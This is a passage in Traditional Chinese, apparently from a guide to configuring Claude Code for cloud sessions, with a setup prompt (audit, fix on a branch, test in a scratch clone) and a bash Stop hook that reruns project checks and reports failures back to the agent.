9. **審查。** PR 上有一個 Claude 審查者，以及一份簡短的 REVIEW.md，說明失敗在這裡代表什麼、要求以檔案和行號作為證據、略過 CI 已經檢查的東西，並把 nit 限制在五個以內。在 Team 或 Enterprise 上，審查者可以是 Claude Ship，Approvals 先採用 observe mode，其政策檔案放在 CODEOWNERS 中，並有一條指名 Code Review 的規則。
10. **Projects。** 雲端 thread 不會載入 repo 的 deny rule 或 hook，所以專案指示要說明完成代表什麼、哪些不可更動，其餘的則必須由 CI 抓到。

## 如何進行

**先看。** 檢查我的 Claude Code 版本、CLAUDE.md 檔案、rules、skills、hooks、.claude/settings.json、測試和 CI 如何執行、CODEOWNERS，以及我預設分支上的規則（使用 gh，唯讀）。有些檔案裡可能有機密，我不希望它們出現在這份對話紀錄中。所以不要打開 ~/.claude.json 和我的 .env 檔案，而對於 ~/.claude/settings.json 和 .claude/settings.local.json，請用 jq 列出鍵名並計算規則數量。給我一張簡短的表格，針對這十點逐一列出我有什麼、缺少什麼、什麼不適用，並告訴我哪三個缺口風險最高以及原因。

**問你找不到答案的事，** 一次一個問題，並附上你最合理的猜測：我使用哪個方案、這裡有什麼無法復原、哪些路徑有風險、由誰審查、合併或評論是否能啟動部署，以及我想先交出哪項任務、它的完成代表什麼。接著提出要修正什麼、要略過什麼。一個我能理解的小型設定，勝過一個完整的設定。

**在新的分支上修正，** 從風險最高的開始，並先確認我沒有未 commit 的變更。對於每項變更，用兩句話告訴我它能保護我免於什麼、給我看 diff，並在我同意後 commit。最後再以一次編輯加入 deny rule，因為它們會立即生效並封鎖你自己的編輯。push、GitHub 設定和我自己的設定檔都留給我，改為給我程式碼片段或步驟。如果有東西被封鎖，告訴我該怎麼做，而不是繞過它。

**向我展示它有效，** 在暫存資料夾中的全新 clone 裡進行，這樣裡面就不會有我任何被忽略的檔案。請自己執行 on-stop.sh，並設定 CLAUDE_CODE_REMOTE=true，以及把 CLAUDE_PROJECT_DIR 設為那個 clone：一次照原樣，一次搭配你故意弄壞的測試。給我看輸出和 exit code，它們應該依序是 0 和 2，之後移除 /tmp/check.tries。只使用假的機密，而且不要做任何真的會發布、push 或部署的事。如果我不是使用 Ubuntu，就改為給我一段提示詞，讓我在雲端 session 中測試。

**最後列出我接下來需要的東西：** 我應該自己執行的指令（例如 /doctor prompt-audit、/permissions、/auto-mode-setup 和 /install-github-app）、要在 GitHub 和 claude.ai 上設定什麼、我的雲端環境的值、第一項任務的 prompt.txt，以及專案指示（如果我有 Projects）。並告訴我你有哪些東西無法檢查。

## Hook 腳本

~~~bash
#!/bin/bash
# .claude/hooks/on-stop.sh

# Only do this in a cloud session
[ "$CLAUDE_CODE_REMOTE" = "true" ] || exit 0
cd "$CLAUDE_PROJECT_DIR" || exit 2

# Your checks pass, so Claude can stop
if bash scripts/check.sh > /tmp/check.log 2>&1 < /dev/null; then
  rm -f /tmp/check.tries; exit 0
fi

# Still failing after three tries, so let Claude stop
echo try >> /tmp/check.tries
if [ "$(wc -l < /tmp/check.tries)" -gt 3 ]; then
  rm -f /tmp/check.tries
  echo '{"systemMessage": "scripts/check.sh is still failing after three tries"}'
  exit 0
fi

# Show Claude what failed, and send it back
echo "scripts/check.sh failed:" >&2
tail -n 80 /tmp/check.log | tail -c 8000 >&2
echo "If a check is wrong or you can't reach something, don't work around it. Say what's blocking you." >&2
echo "Checks failed"
exit 2
~~~
```

你也可以看看我們[文件中的最佳實務](https://code.claude.com/docs/en/best-practices)，或觀看[我的演講](https://youtu.be/vlfCjWuv4es)，了解更多相關內容。
